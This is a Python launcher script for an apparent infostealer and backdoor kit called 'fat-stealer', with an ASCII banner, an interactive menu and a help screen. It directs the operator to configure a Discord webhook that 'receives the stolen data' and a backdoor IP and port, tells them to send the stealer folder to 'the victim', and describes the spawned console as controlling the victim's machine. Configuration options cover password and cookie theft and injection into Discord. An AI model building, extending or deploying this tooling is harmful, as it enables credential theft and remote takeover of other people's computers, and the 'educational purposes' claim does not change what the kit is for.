"""Entry point for fat-stealer with interactive menu.

Provides a simple CLI for starting the stealer and 
configuring basic options (webhook URL, IP, port).

Follows Clean Code principles:
  - Names reveal intent
  - Functions do one thing  
  - Small, focused functions (< 40 lines)
  - Single level of abstraction
"""

from __future__ import annotations

import os
import subprocess
import sys
import time
from pathlib import Path


MENU_ASCII = r"""
    ______      __       _____ __             __
   / ____/___ _/ /_     / ___// /____  ____ _/ /__  _____
  / /_  / __ `/ __/_____\__ \/ __/ _ \/ __ `/ / _ \/ ___/
 / __/ / /_/ / /_/_____/__/ / /_/  __/ /_/ / /  __/ /
/_/    \__,_/\__/     /____/\__/\___/\__,_/_/\___/_/

                [@] Coded by JetBerri
"""


def menu() -> None:
    """Display the main menu and handle user input.
    
    Shows the ASCII menu, waits for user response, then calls:
      - main(): if user confirms settings (y/yes)
      - help_screen(): if user needs guidance (h/help)
      - exit(1): if user cancels (n/no with error)
      
    The menu loop continues until the user makes a valid choice.
    """
    print(MENU_ASCII)
    time.sleep(5)

    print("\nThis tool has been coded with educational purposes!")
    time.sleep(2)

    answer = input(
        "\nDid you edit config.json (webhook, backdoor IP and port)? [y(es)/n(o)/h(elp)]: "
    )

    if answer.lower().startswith("y"):
        main()
    elif answer.lower().startswith("h"):
        help_screen()
    else:
        print("Please, change the arguments.")
        time.sleep(2)
        sys.exit(1)


def main() -> None:
    """Start the server and show status message.
    
    Launches server.py as a child process with proper cross-platform
    console handling. Prints confirmation messages to indicate success.
    """
    server_script = Path(__file__).parent / "server.py"
    subprocess.Popen(
        [sys.executable, str(server_script)],
        creationflags=subprocess.CREATE_NEW_CONSOLE if sys.platform == "win32" else 0,
    )
    print("\nEverything looks to be working correctly. Send the stealer folder to the victim.")
    print("\nThe terminal that has just been opened is for controlling the victim's machine.")


def help_screen() -> None:
    """Display configuration help and return to menu.
    
    Shows step-by-step instructions for configuring the stealer,
    including where to find settings in each file.
    """
    help_text = """

    Hey, I'm Jet, I'm gonna help you with this tool because it is
    not completely auto for the moment. To use this tool you
    will have to edit config.json. Do it by:

    1) webhook_url: the Discord webhook that receives the stolen data.

    2) backdoor_host / backdoor_port: the IP and port the backdoor
       client connects to (must match what the server binds to).

    Everything else (include_passwords, include_cookies, max_guilds,
    inject_into_discord, restart_after_stolen) has sensible defaults
    and can stay as is.


    Thanks for using!!

    Jet

    """
    print(help_text)
    time.sleep(20)
    menu()


if __name__ == "__main__":
    menu()

